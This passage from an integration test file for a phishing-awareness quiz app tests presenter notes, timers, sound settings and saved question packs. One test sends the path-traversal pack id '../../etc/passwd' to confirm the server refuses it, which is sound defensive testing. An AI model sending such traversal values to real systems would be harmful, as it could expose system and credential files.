    ok(csv.includes('"Say hello, then ask the room."'), 'questionsToCsv: notes value exported');
    const back = questionsFromCsv(csv);
    ok(back.main[0].notes === 'Say hello, then ask the room.', 'questionsFromCsv: notes round-trip');
    const legacy = questionsFromCsv(CSV_REQUIRED_HEADERS.join(',') + '\nmain,Q,a,b,c,d,A,L\n');
    ok(legacy.main.length === 1 && legacy.main[0].notes === '', 'questionsFromCsv: a file without the notes column still imports');
    ok(JSON.stringify(CSV_REQUIRED_HEADERS) === JSON.stringify(['section','question','optionA','optionB','optionC','optionD','correct','lesson']), 'required CSV columns are unchanged');
  }

  section('Presenter: /present is for host and admin sessions');
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const host = await loginAs('host', process.env.HOST_TOKEN);
  {
    const anon = await request('GET', '/present');
    ok(anon.status === 302 && /\/auth\/login/.test(anon.headers.location || ''), '/present anonymous → redirect to login');
    const h = await request('GET', '/present', { headers: { Cookie: host.cookie } });
    ok(h.status === 200 && h.body.includes('present:hello'), '/present as host → 200 with the presenter page');
    ok(!h.body.includes('__CSP_NONCE__') && /<script nonce="[A-Za-z0-9+/=]{20,}">/.test(h.body), '/present: script carries the per-response nonce');
    const a = await request('GET', '/present', { headers: { Cookie: admin.cookie } });
    ok(a.status === 200, '/present as admin → 200');
    ok(h.body.includes('id="notes"') && h.body.includes('id="nextBody"') && h.body.includes('id="waitingNames"'), '/present: notes, next-up and still-to-answer panels present');
    ok(h.body.includes("'PageDown', 'ArrowRight'") && h.body.includes("'PageUp', 'ArrowLeft'") && h.body.includes('id="clickerPill"') && h.body.includes('id="reviewBanner"'), '/present: clicker keys (Page Down/Up, arrows), armed pill and past-reveal banner');
    const adminPage = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(adminPage.includes('href="/present"') && adminPage.includes('data-field="notes"'), 'admin: Open Presenter View link and a Presenter notes field per question');
    ok(adminPage.includes("localStorage.setItem(TAB_STORAGE_KEY, name)") && adminPage.includes("history.replaceState(null, '', '#' + name)") && adminPage.includes("window.addEventListener('hashchange'"), 'admin: the active tab is kept in the URL hash and localStorage and restored on load');
    ok(adminPage.includes('if (dirty && (questions.length || bonusQuestions.length))') && adminPage.includes('if (dirty && !awaitingBankChange)'), 'admin: a reconnect or another admin\'s save no longer discards unsaved question edits');
  }

  section('Presenter: present:hello needs a signed-in host or admin');
  {
    const p = await openWs();
    p.send(JSON.stringify({ type: 'present:hello' }));
    const err = await waitMessage(p, m => m.type === 'error', 2000).catch(() => null);
    ok(err && /Not signed in/.test(err.error), 'present:hello from a player socket is refused');
    await pause(50);
    ok(p.readyState === WebSocket.CLOSED || p.readyState === WebSocket.CLOSING, 'the refused socket is closed');
  }

  // Admin socket to drive the game; presenter socket (host role) to observe.
  const aws = await openWs({ cookie: admin.cookie });
  let adminState = null;
  aws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminState = m.state; } catch {} });
  aws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(aws, m => m.type === 'admin:init');
  const hostAction = (action, payload) => aws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
  async function until(pred, timeout = 3000) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeout) { if (adminState && pred(adminState)) return adminState; await pause(20); }
    return null;
  }
  const pws = await openWs({ cookie: host.cookie });
  let presentState = null, presentCount = 0;
  pws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'present:state') { presentState = m.state; presentCount++; } } catch {} });
  pws.send(JSON.stringify({ type: 'present:hello' }));
  async function untilPresent(pred, timeout = 3000) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeout) { if (presentState && pred(presentState)) return presentState; await pause(20); }
    return null;
  }
  const hws = await openWs({ cookie: host.cookie });
  let hostState = null;
  hws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'host:state') hostState = m.state; } catch {} });
  hws.send(JSON.stringify({ type: 'host:hello' }));
  const sockets = [];

  section('Presenter: notes and the answer reach /present only');
  {
    ok(await untilPresent(s => s.phase != null), 'present:hello answers with present:state');
    const before = adminState && adminState.joinCode;
    hostAction('reset-game');
    await until(s => s.phase === 'lobby' && s.joinCode !== before);
    const notes1 = 'Q1 story: the invoice that cost $40k. Ask who checks the From address.';
    aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:update', payload: {
      main: [
        { q: 'Which sender is fake?', options: ['paypal.com', 'paypa1.com', 'Both', 'Neither'], correct: 1, lesson: 'Look-alike domains swap letters for numbers.', notes: notes1 },
        { q: 'Second question?', options: ['a', 'b', 'c', 'd'], correct: 2, lesson: 'Second lesson.', notes: 'Q2 notes.' }
      ],
      bonus: [{ q: 'Tiebreak?', options: ['1', '2', '3', '4'], correct: 0, lesson: 'Bonus lesson.', notes: 'Bonus notes.' }]
    } }));
    const saved = await waitMessage(aws, m => m.type === 'admin:questions', 3000);
    ok(saved.questions[0].notes === notes1 && saved.bonusQuestions[0].notes === 'Bonus notes.', 'admin:questions carries the saved notes');
    const onDisk = JSON.parse(fs.readFileSync(QUESTIONS_PATH, 'utf8'));
    ok(onDisk.main[0].notes === notes1, 'notes are persisted in questions.json');
    const lobby = await untilPresent(s => s.phase === 'lobby' && s.totalQuestions === 2);
    ok(lobby && lobby.nextUp && lobby.nextUp.label === 'Question 1' && lobby.nextUp.notes === notes1 && lobby.nextUp.correct === 1, 'lobby: next up is question 1 with its notes and answer');

    const joinCode = adminState.joinCode;
    async function join(name) {
      const w = await openWs();
      w.send(JSON.stringify({ type: 'player:join', name, email: name.toLowerCase() + '@test.example', joinCode }));
      await waitMessage(w, m => m.type === 'player:joined');
      sockets.push(w);
      return w;
    }
    const p1 = await join('Ada');
    const p2 = await join('Bob');
    await until(s => s.playerCount === 2);
    hostAction('start-game');
    const q1 = await untilPresent(s => s.phase === 'question' && s.questionIndex === 0 && s.playerCount === 2);
    ok(q1 && q1.currentQuestion && q1.currentQuestion.correct === 1 && q1.currentQuestion.lesson.startsWith('Look-alike'), 'question phase: the presenter sees the correct answer and the lesson before the reveal');
    ok(q1.currentQuestion.notes === notes1, 'question phase: the presenter sees the notes');
    ok(q1.currentQuestion.label === 'Question 1', 'question phase: card carries its label');
    ok(q1.nextUp && q1.nextUp.label === 'Question 2' && q1.nextUp.notes === 'Q2 notes.', 'question phase: next up is question 2 with its notes');
    ok(q1.stillToAnswer.length === 2 && q1.stillToAnswer.every(p => p.online), 'question phase: both players still to answer, both online');
    ok(q1.liveAnswerTally && q1.liveAnswerTally.answeredAlive === 0, 'question phase: live answer split is included');

    await until(s => s.phase === 'question');
    ok(hostState && hostState.phase === 'question' && hostState.currentQuestion && hostState.currentQuestion.correct === null && hostState.currentQuestion.lesson === null && !('notes' in hostState.currentQuestion), 'board: still no answer, lesson or notes before the reveal');
    let phone = null;
    const grab = raw => { try { const m = JSON.parse(raw); if (m.type === 'player:state') phone = m.state; } catch {} };
    p1.on('message', grab);
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    const afterAnswer = await untilPresent(s => s.stillToAnswer.length === 1);
    ok(afterAnswer && afterAnswer.stillToAnswer[0].name === 'Bob', 'after Ada answers, only Bob is still to answer');
    await pause(50);
    ok(phone && phone.question && !('notes' in phone.question) && phone.question.revealedCorrect === null, 'phone: no notes and no answer in player:state');
    const lessons = await request('GET', '/lessons.json', { headers: { Cookie: host.cookie } });
    ok(lessons.status === 200 && !lessons.body.includes('notes') && !lessons.body.includes('Q1 story'), '/lessons.json does not carry notes');
    const csvOut = await request('GET', '/questions.csv', { headers: { Cookie: admin.cookie } });
    ok(csvOut.status === 200 && csvOut.body.includes('Q1 story'), '/questions.csv exports the notes column');

    hostAction('close-question');
    const rev = await untilPresent(s => s.phase === 'reveal');
    ok(rev && rev.stillToAnswer.length === 0 && rev.audienceTally && rev.currentQuestion.correct === 1, 'reveal: still-to-answer is empty and the tally is present');
    ok(Array.isArray(rev.history) && rev.history.length === 0, 'reveal: the current reveal is the live card, not history');
    hostAction('next-question');
    const q2 = await untilPresent(s => s.phase === 'question' && s.questionIndex === 1);
    ok(q2 && q2.currentQuestion.notes === 'Q2 notes.' && q2.nextUp && q2.nextUp.end === true, 'question 2: its notes; next up is the end of the game (one survivor)');
    const h1 = q2.history && q2.history[0];
    ok(q2.history.length === 1 && h1.label === 'Question 1' && h1.correct === 1 && h1.notes === notes1 && !('image' in h1), 'question 2: history holds question 1 with its answer and notes (no image)');
    ok(h1.tally && h1.tally.counts[1] === 1 && h1.tally.answered === 1 && h1.tally.wasAlive === 2 && h1.tally.correct === 1, 'history: the room split for question 1 (Ada right, Bob no answer)');
    ok(hostState && !('history' in hostState), 'board: host:state carries no history');
    ok(q2.stillToAnswer.length === 1 && q2.stillToAnswer[0].name === 'Ada', 'question 2: only the survivor is still to answer');
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await untilPresent(s => s.stillToAnswer.length === 0);
    hostAction('close-question');
    await untilPresent(s => s.phase === 'reveal' && s.questionIndex === 1);
    hostAction('next-question');
    const end = await untilPresent(s => s.phase === 'end');
    ok(end && end.nextUp === null && end.currentQuestion === null, 'end: no current question and nothing next');
  }

  section('Presenter: tiebreaker is announced as next only when more than one player survives');
  {
    const before = adminState.joinCode;
    hostAction('reset-game');
    await until(s => s.phase === 'lobby' && s.joinCode !== before);
    const joinCode = adminState.joinCode;
    const ws = [];
    for (const name of ['Cy', 'Di']) {
      const w = await openWs();
      w.send(JSON.stringify({ type: 'player:join', name, email: name.toLowerCase() + '@test.example', joinCode }));
      await waitMessage(w, m => m.type === 'player:joined');
      ws.push(w); sockets.push(w);
    }
    await until(s => s.playerCount === 2);
    hostAction('start-game');
    await untilPresent(s => s.phase === 'question' && s.questionIndex === 0 && s.playerCount === 2);
    ws.forEach(w => w.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 })));
    await untilPresent(s => s.stillToAnswer.length === 0);
    hostAction('close-question');
    await untilPresent(s => s.phase === 'reveal');
    hostAction('next-question');
    const q2 = await untilPresent(s => s.phase === 'question' && s.questionIndex === 1);
    ok(q2 && q2.nextUp && q2.nextUp.label === 'Tiebreaker 1' && q2.nextUp.conditional && q2.nextUp.notes === 'Bonus notes.', 'last question with two survivors: next up is the tiebreaker, marked conditional');
    ws.forEach(w => w.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 })));
    await untilPresent(s => s.stillToAnswer.length === 0);
    hostAction('close-question');
    await untilPresent(s => s.phase === 'reveal' && s.questionIndex === 1);
    hostAction('next-question');
    const b1 = await untilPresent(s => s.phase === 'question' && s.inBonus);
    ok(b1 && b1.currentQuestion.label === 'Tiebreaker 1' && b1.currentQuestion.notes === 'Bonus notes.' && b1.nextUp && b1.nextUp.end, 'tiebreaker: its label and notes; the end is next');
    ok(b1.history.length === 2 && b1.history[1].label === 'Question 2' && b1.history[1].tally.answered === 2, 'tiebreaker: history holds both main questions in order');
  }

  hostAction('reset-game');
  await until(s => s.phase === 'lobby');
  aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
  await waitMessage(aws, m => m.type === 'admin:questions', 3000).catch(() => null);
  sockets.forEach(w => { try { w.close(); } catch {} });
  try { aws.close(); pws.close(); hws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// Question timer
// ----------------------------------------------------------------------------
async function questionTimerTests() {
  const pause = ms => new Promise(r => setTimeout(r, ms));
  const { sanitizeQuestionSeconds, questionSecondsFor, QUESTION_SECONDS_MIN, QUESTION_SECONDS_MAX } = srv;

  section('Timer: settings and per-question limits validate');
  {
    ok(validateBranding({}).questionSeconds === 45, 'default question timer is 45 s');
    ok(validateBranding({ questionSeconds: 0 }).questionSeconds === 0, '0 turns the timer off');
    ok(validateBranding({ questionSeconds: '90' }).questionSeconds === 90, 'a numeric string is accepted');
    let threw = 0;
    for (const bad of [3, 601, -1, 4.5, 'soon']) { try { validateBranding({ questionSeconds: bad }); } catch { threw++; } }
    ok(threw === 5, `out-of-range values are rejected (${QUESTION_SECONDS_MIN}-${QUESTION_SECONDS_MAX} or 0)`);
    ok(validateBranding({ questionSeconds: 'soon' }, { tolerant: true }).questionSeconds === 45, 'tolerant mode keeps the default');
    ok(sanitizeQuestionSeconds(30) === 30 && sanitizeQuestionSeconds('30') === 30 && sanitizeQuestionSeconds(0) === 0 && sanitizeQuestionSeconds(2) === 0 && sanitizeQuestionSeconds(undefined) === 0, 'per-question seconds: in range kept, otherwise 0 (default)');
    ok(questionSecondsFor({ seconds: 20 }) === 20, 'a question with its own limit wins');
    let bad = false;
    try { srv.sanitizeAndValidateQuestionList([{ q: 'Q', options: ['a','b','c','d'], correct: 0, lesson: '', seconds: 2 }], 'main'); } catch { bad = true; }
    ok(bad, 'validation rejects a 2-second question');
    const csv = questionsToCsv([{ q: 'Q1', options: ['a','b','c','d'], correct: 1, lesson: 'L1', seconds: 20 }], []);
    ok(csv.split('\n')[0].includes('"seconds"') && questionsFromCsv(csv).main[0].seconds === 20, 'CSV round-trips the seconds column');
    ok(questionsFromCsv('section,question,optionA,optionB,optionC,optionD,correct,lesson\nmain,Q,a,b,c,d,A,L\n').main[0].seconds === 0, 'CSV without the column: default');
  }

  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const aws = await openWs({ cookie: admin.cookie });
  let adminState = null;
  aws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminState = m.state; } catch {} });
  aws.send(JSON.stringify({ type: 'admin:hello' }));
  const init = await waitMessage(aws, m => m.type === 'admin:init');
  const hostAction = (action, payload) => aws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
  async function until(pred, timeout = 3000) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeout) { if (adminState && pred(adminState)) return adminState; await pause(20); }
    return null;
  }
  const brandingNow = await (await fetch(`http://127.0.0.1:${getPort()}/branding.json`)).json();
  async function setSeconds(n) {
    aws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { ...brandingNow, questionSeconds: n } } }));
    await waitMessage(aws, m => m.type === 'branding:saved' || m.type === 'branding:updated' || m.type === 'error', 3000).catch(() => null);
  }
  const sockets = [];

  section('Timer: the deadline is on every state; answers lock when it fires; the host still reveals');
  {
    const before = adminState && adminState.joinCode;
    hostAction('reset-game');
    await until(s => s.phase === 'lobby' && s.joinCode !== before);
    aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:update', payload: { main: [
      { q: 'Timed?', options: ['a', 'b', 'c', 'd'], correct: 1, lesson: 'L1' },
      { q: 'Own limit?', options: ['a', 'b', 'c', 'd'], correct: 2, lesson: 'L2', seconds: 20 }
    ], bonus: [] } }));
    await waitMessage(aws, m => m.type === 'admin:questions', 3000);
    await setSeconds(5);
    const joinCode = adminState.joinCode;
    const p1 = await openWs(); sockets.push(p1);
    let phone = null;
    p1.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'player:state') phone = m.state; } catch {} });
    p1.send(JSON.stringify({ type: 'player:join', name: 'Tim', email: 'tim@test.example', joinCode }));
    await waitMessage(p1, m => m.type === 'player:joined');
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const hws = await openWs({ cookie: host.cookie }); sockets.push(hws);
    let hostState = null;
    hws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'host:state') hostState = m.state; } catch {} });
    hws.send(JSON.stringify({ type: 'host:hello' }));
    await until(s => s.playerCount === 1);

    const t0 = Date.now();
    hostAction('start-game');
    const q1 = await until(s => s.phase === 'question' && s.questionIndex === 0);
    ok(q1.timer && q1.timer.seconds === 5 && !q1.timer.locked && q1.timer.deadlineAt >= t0 + 4900 && q1.timer.deadlineAt <= Date.now() + 5100, 'admin:state.timer: 5 s deadline, not locked');
    ok(Math.abs(q1.timer.serverNow - Date.now()) < 1500, 'timer carries serverNow for clock correction');
    await pause(80);
    ok(hostState && hostState.timer && hostState.timer.seconds === 5, 'host:state carries the timer');
    ok(phone && phone.timer && phone.timer.seconds === 5, 'player:state carries the timer');

    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await until(s => s.answeredCount === 1);
    const locked = await until(s => s.timer && s.timer.locked, 7000);
    ok(locked && locked.phase === 'question', 'when time is up answers lock and the question stays open (the host reveals)');
    ok(Date.now() - t0 >= 4900, 'the lock fired no earlier than the deadline');
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await pause(150);
    hostAction('cancel-lifeline-vote');
    await pause(100);
    ok(adminState.players[0].currentAnswer === 0 && adminState.liveAnswerTally.changeEvents === 0, 'an answer after the lock is refused (the earlier pick stands)');
    ok(phone && phone.timer && phone.timer.locked, 'phone: timer.locked');
    ok(adminState.timer.locked && hostState.timer.locked, 'admin and board see locked');

    hostAction('close-question');
    const rev = await until(s => s.phase === 'reveal');
    ok(rev.timer === null, 'reveal: no timer');
    ok(rev.players[0].alive === false, 'Tim answered A (wrong) → out, as scored at close');

    hostAction('next-question');
    const q2 = await until(s => s.phase === 'question' && s.questionIndex === 1);
    ok(q2.timer && q2.timer.seconds === 20 && !q2.timer.locked, "question 2 uses its own 20 s limit over the 5 s default");
    hostAction('rewind-to', { index: 0 });
    const rw = await until(s => s.phase === 'question' && s.questionIndex === 0 && s.rewinds === 1);
    ok(rw.timer && rw.timer.seconds === 5 && !rw.timer.locked && rw.timer.deadlineAt > Date.now() + 4000, 'rewind restarts the timer');
    hostAction('return-to-lobby');
    const lobby = await until(s => s.phase === 'lobby');
    ok(lobby.timer === null, 'back to lobby: timer cleared');
    await pause(5200);
    hostAction('cancel-lifeline-vote');
    await pause(100);
    ok(adminState.phase === 'lobby' && !adminState.answersLocked, 'a cleared timer never fires later');
  }

  section('Timer: 0 turns it off');
  {
    await setSeconds(0);
    hostAction('start-game');
    const q1 = await until(s => s.phase === 'question' && s.questionIndex === 0);
    ok(q1.timer === null, 'questionSeconds 0: no timer on the state');
    hostAction('close-question');
    await until(s => s.phase === 'reveal');
    hostAction('next-question');
    const q2 = await until(s => s.phase === 'question' && s.questionIndex === 1);
    ok(q2.timer && q2.timer.seconds === 20, 'a per-question limit still applies with the default off');
    hostAction('return-to-lobby');
    await until(s => s.phase === 'lobby');
  }

  section('Sound toggles: Admin → Branding can hide the speaker buttons');
  {
    ok(validateBranding({}).showSoundToggleBoard === true && validateBranding({}).showSoundTogglePhones === true, 'both speaker buttons shown by default');
    ok(validateBranding({ showSoundToggleBoard: false }).showSoundToggleBoard === false && validateBranding({ showSoundTogglePhones: 0 }).showSoundTogglePhones === false, 'either can be switched off');
    const envBak = { b: process.env.SHOW_SOUND_TOGGLE_BOARD, p: process.env.SHOW_SOUND_TOGGLE_PHONES };
    process.env.SHOW_SOUND_TOGGLE_BOARD = 'false'; process.env.SHOW_SOUND_TOGGLE_PHONES = 'no';
    const fromEnv = brandingFromEnv();
    ok(fromEnv.showSoundToggleBoard === false && fromEnv.showSoundTogglePhones === false, 'SHOW_SOUND_TOGGLE_BOARD / _PHONES env vars');
    if (envBak.b === undefined) delete process.env.SHOW_SOUND_TOGGLE_BOARD; else process.env.SHOW_SOUND_TOGGLE_BOARD = envBak.b;
    if (envBak.p === undefined) delete process.env.SHOW_SOUND_TOGGLE_PHONES; else process.env.SHOW_SOUND_TOGGLE_PHONES = envBak.p;
    const b = await (await fetch(`http://127.0.0.1:${getPort()}/branding.json`)).json();
    ok('showSoundToggleBoard' in b && 'showSoundTogglePhones' in b, '/branding.json carries both flags for the board and the phones');
    const hostPage = (await request('GET', '/host', { headers: { Cookie: (await loginAs('host', process.env.HOST_TOKEN)).cookie } })).body;
    ok(hostPage.includes('.audio-toggle[hidden]{display:none}'), 'board: the hidden attribute beats the button\'s display:flex');
    ok(hostPage.includes("document.getElementById('audioToggle').hidden = !showSoundToggle") && hostPage.includes("localStorage.getItem('omegaquiz_host_audio')") && hostPage.includes("e.key === 'm' || e.key === 'M'"), 'board: hides the button, remembers the sound state, M toggles');
    const phonePage = (await request('GET', '/')).body;
    ok(phonePage.includes('t.hidden = !presentationDramatic || !showSoundToggle') && phonePage.includes('b.showSoundTogglePhones !== false'), 'phone: hides the button when the setting is off');
    const adminPage = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(adminPage.includes('id="brandingSoundToggleBoardInput"') && adminPage.includes('id="brandingSoundTogglePhonesInput"'), 'admin: two switches under Presentation');
  }

  section('Timer: the pages draw it');
  {
    const hostPage = (await request('GET', '/host', { headers: { Cookie: (await loginAs('host', process.env.HOST_TOKEN)).cookie } })).body;
    ok(hostPage.includes('id="timerRing"') && hostPage.includes('serverNow - Date.now()'), 'board: timer ring, corrected by serverNow');
    const phonePage = (await request('GET', '/')).body;
    ok(phonePage.includes('id="timerBar"') && phonePage.includes('timerLocked(s)'), 'phone: timer bar and answers disabled once locked');
    const adminPage = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(adminPage.includes('id="brandingQuestionSecondsInput"') && adminPage.includes('data-field="seconds"') && adminPage.includes('id="snapTimer"'), 'admin: timer setting, per-question limit and time-left tile');
    const presentPage = (await request('GET', '/present', { headers: { Cookie: admin.cookie } })).body;
    ok(presentPage.includes('id="timerPill"'), 'presenter: timer pill');
  }

  await setSeconds(brandingNow.questionSeconds === undefined ? 45 : brandingNow.questionSeconds);
  aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
  await waitMessage(aws, m => m.type === 'admin:questions', 3000).catch(() => null);
  sockets.forEach(w => { try { w.close(); } catch {} });
  try { aws.close(); } catch {}
  void init;
}

// ----------------------------------------------------------------------------
// Pack library
// ----------------------------------------------------------------------------
async function packLibraryTests() {
  const pause = ms => new Promise(r => setTimeout(r, ms));
  const { PACKS_DIR, PACK_ID_RE, PACK_AUTO_KEEP, listPacks } = srv;
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const aws = await openWs({ cookie: admin.cookie });
  let adminState = null, lastPacks = null, bank = null;
  aws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminState = m.state; if (m.type === 'packs:list') lastPacks = m.packs; if (m.type === 'admin:questions') bank = m; } catch {} });
  aws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(aws, m => m.type === 'admin:init');
  const act = (action, payload) => aws.send(JSON.stringify({ type: 'admin:action', action, payload: payload || {} }));
  const hostAction = (action, payload) => act('game:host-action', { hostAction: action, hostPayload: payload || {} });
  async function until(pred, timeout = 3000) { const t0 = Date.now(); while (Date.now() - t0 < timeout) { if (adminState && pred(adminState)) return adminState; await pause(20); } return null; }
  const reply = types => waitMessage(aws, m => types.includes(m.type), 3000);

  section('Packs: save, list, load, rename, duplicate, delete');
  {
    hostAction('reset-game');
    await until(s => s.phase === 'lobby');
    act('questions:reset-defaults');
    await waitMessage(aws, m => m.type === 'admin:questions', 3000);
    act('packs:save', { title: '  Phishing — October  ', tagline: 'Cohort A' });
    const saved = await reply(['packs:saved', 'error']);
    await reply(['packs:list']).catch(() => null); // the save also broadcasts the list
    ok(saved.type === 'packs:saved' && saved.pack.title === 'Phishing — October' && saved.pack.mainCount === 10 && saved.pack.bonusCount === 5, `packs:save stores the live bank as a pack (${saved.error || saved.pack.id})`);
    const id = saved.pack.id;
    ok(PACK_ID_RE.test(id) && id.startsWith('phishing-october-'), 'pack id is a slug of the title plus a suffix');
    ok(fs.existsSync(path.join(PACKS_DIR, id + '.json')), 'the pack is a file under DATA_DIR/packs');
    const onDisk = JSON.parse(fs.readFileSync(path.join(PACKS_DIR, id + '.json'), 'utf8'));
    ok(onDisk.title === 'Phishing — October' && onDisk.tagline === 'Cohort A' && onDisk.main.length === 10 && onDisk.auto === false, 'pack file carries title, tagline and both sections');
    act('packs:list');
    const list = await reply(['packs:list']);
    ok(list.packs.length === 1 && list.packs[0].id === id && list.packs[0].hasImages === false, 'packs:list returns the summary');

    // Load with a different bank live: the live bank is snapshotted first.
    act('questions:update', { main: [{ q: 'Only one?', options: ['a', 'b', 'c', 'd'], correct: 0, lesson: 'L' }], bonus: [] });
    await waitMessage(aws, m => m.type === 'admin:questions', 3000);
    const brandingBefore = await (await fetch(`http://127.0.0.1:${getPort()}/branding.json`)).json();
    lastPacks = null;
    act('packs:load', { packId: id, applyBranding: false });
    const loaded = await reply(['packs:loaded', 'error']);
    await reply(['packs:list']).catch(() => null);
    ok(loaded.type === 'packs:loaded' && loaded.pack.id === id && loaded.brandingUpdated === false && loaded.snapshotId, `packs:load replaces the bank and reports the snapshot (${loaded.error || ''})`);
    await pause(100);
    ok(bank && bank.questions.length === 10 && bank.bonusQuestions.length === 5, 'admin:questions carries the loaded pack');
    const brandingAfter = await (await fetch(`http://127.0.0.1:${getPort()}/branding.json`)).json();
    ok(brandingAfter.quizTitle === brandingBefore.quizTitle, 'applyBranding:false leaves the quiz title alone');
    const packsNow = listPacks();
    const auto = packsNow.find(p => p.auto);
    ok(auto && auto.mainCount === 1 && /^Auto: before loading/.test(auto.title), 'the replaced one-question bank is kept as an automatic snapshot');
    ok(packsNow[0].id === loaded.snapshotId || packsNow[0].id === id, 'list is newest first');

    act('packs:load', { packId: id, applyBranding: true });
    const loaded2 = await reply(['packs:loaded', 'error']);
    await reply(['packs:list']).catch(() => null);
    ok(loaded2.type === 'packs:loaded' && loaded2.brandingUpdated === true, 'applyBranding:true switches the quiz title');
    const b2 = await (await fetch(`http://127.0.0.1:${getPort()}/branding.json`)).json();
    ok(/Phishing/.test(b2.quizTitle) && /Cohort A/.test(b2.tagline), 'quiz title and tagline now come from the pack');

    act('packs:rename', { packId: id, title: 'Phishing — November', tagline: 'Cohort B' });
    const l3 = await reply(['packs:list', 'error']);
    ok(l3.type === 'packs:list' && l3.packs.find(p => p.id === id).title === 'Phishing — November' && l3.packs.find(p => p.id === id).tagline === 'Cohort B', 'rename changes title and tagline');
    act('packs:duplicate', { packId: id });
    const l4 = await reply(['packs:list', 'error']);
    const copy = l4.packs.find(p => p.title === 'Phishing — November (copy)');
    ok(copy && copy.id !== id && copy.mainCount === 10, 'duplicate makes a copy under a new id');
    act('packs:save', { packId: copy.id });
    const over = await reply(['packs:saved', 'error']);
    await reply(['packs:list']).catch(() => null); // drain the save's own list broadcast
    ok(over.type === 'packs:saved' && over.pack.id === copy.id && over.pack.title === 'Phishing — November (copy)', 'save with packId overwrites the questions and keeps the name');
    act('packs:delete', { packId: copy.id });
    const l5 = await reply(['packs:list', 'error']);
    ok(l5.type === 'packs:list' && !l5.packs.find(p => p.id === copy.id) && !fs.existsSync(path.join(PACKS_DIR, copy.id + '.json')), 'delete removes the file');
    act('packs:delete', { packId: 'nope-000000' });
    const del2 = await reply(['error', 'packs:list']);
    ok(del2.type === 'error' && /no such pack/.test(del2.error), 'deleting an unknown pack is an error');
    act('packs:load', { packId: '../../etc/passwd' });
    const bad = await reply(['error', 'packs:loaded']);
    ok(bad.type === 'error', 'a pack id that is not a slug is refused');

    const dl = await request('GET', `/packs/${id}.json`, { headers: { Cookie: admin.cookie } });
    ok(dl.status === 200 && /attachment/.test(dl.headers['content-disposition'] || '') && JSON.parse(dl.body).main.length === 10 && JSON.parse(dl.body).title === 'Phishing — November', 'GET /packs/:id.json exports the pack in import format');
    const anon = await request('GET', `/packs/${id}.json`);
    ok(anon.status === 302, 'the export is admin-only');
    const missing = await request('GET', '/packs/nope-000000.json', { headers: { Cookie: admin.cookie } });
    ok(missing.status === 404, 'unknown pack → 404');
  }

  section('Packs: clear all, empty-bank refusal, snapshots pruned, load refused mid-game');
  {
    act('questions:clear');
    const cleared = await reply(['questions:cleared', 'error']);
    await reply(['packs:list']).catch(() => null);
    ok(cleared.type === 'questions:cleared' && cleared.removed === 15 && cleared.snapshotId, 'questions:clear empties the bank and snapshots it');
    await until(s => s.totalQuestions === 0);
    ok(adminState.totalQuestions === 0 && JSON.parse(fs.readFileSync(QUESTIONS_PATH, 'utf8')).main.length === 0, 'the bank is empty on the state and on disk');
    act('packs:save', { title: 'Nothing' });
    const empty = await reply(['error', 'packs:saved']);
    ok(empty.type === 'error' && /empty/.test(empty.error), 'saving an empty bank is refused');

    // Load repeatedly: only the last PACK_AUTO_KEEP snapshots survive.
    const keep = listPacks().find(p => !p.auto);
    for (let i = 0; i < PACK_AUTO_KEEP + 3; i++) {
      act('packs:load', { packId: keep.id, applyBranding: false });
      await reply(['packs:loaded', 'error']);
      await reply(['packs:list']).catch(() => null);
    }
    const autos = listPacks().filter(p => p.auto);
    ok(autos.length <= PACK_AUTO_KEEP, `at most ${PACK_AUTO_KEEP} automatic snapshots are kept (${autos.length})`);

    hostAction('start-game');
    await until(s => s.phase === 'question');
    act('packs:load', { packId: keep.id, applyBranding: false });
    const refused = await reply(['error', 'packs:loaded']);
    ok(refused.type === 'error' && /lobby/.test(refused.error), 'load is refused during a question');
    act('questions:clear');
    const refused2 = await reply(['error', 'questions:cleared']);
    ok(refused2.type === 'error', 'clear is refused during a question');
    act('packs:save', { title: 'Mid-game save' });
    const midSave = await reply(['packs:saved', 'error']);
    await reply(['packs:list']).catch(() => null);
    ok(midSave.type === 'packs:saved', 'saving the bank as a pack is allowed mid-game');
    hostAction('return-to-lobby');
    await until(s => s.phase === 'lobby');
  }

  section('Packs: admin page markup');
  {
    const page = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(page.includes('id="packsPanel"') && page.includes('id="packSaveBtn"') && page.includes('id="clearBankBtn"'), 'admin: Packs panel with Save bank as pack and Clear all');
    ok(page.includes('.pack-save[hidden]{display:none}'), 'admin: the save-as-pack form is really hidden until asked for');
